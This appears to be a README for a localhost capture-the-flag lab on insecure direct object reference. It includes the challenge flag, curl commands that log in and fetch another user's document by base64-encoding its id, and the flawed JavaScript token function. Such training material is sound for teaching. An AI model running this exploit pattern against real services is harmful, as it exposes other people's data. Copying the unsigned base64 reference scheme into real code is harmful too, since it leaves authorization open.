# Indirect Reference Bypass — Easy

**Category:** 05-idor
**Flag:** `FLAG{indirect_ref_easy_ok}`

## Objective

Documents are referenced by an opaque-looking token instead of a raw
id. "Opaque" isn't the same as "secure."

## Run

```bash
./run.sh   # port 13101
```

## Curl

```bash
TOKEN=$(curl -s -X POST http://localhost:13101/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' > /dev/null
curl -s -X POST http://localhost:13101/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

REF=$(python3 -c "import base64;print(base64.b64encode(b'1').decode())")
curl -s "http://localhost:13101/api/documents/ref/$REF" -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
function toRef(id) { return Buffer.from(String(id)).toString('base64'); }  // 🚨 just base64
```

The "secure reference token" is `base64(id)` with nothing else — no
secret, no signature, no ownership check on the other end either. Any
base64-decodable string works.
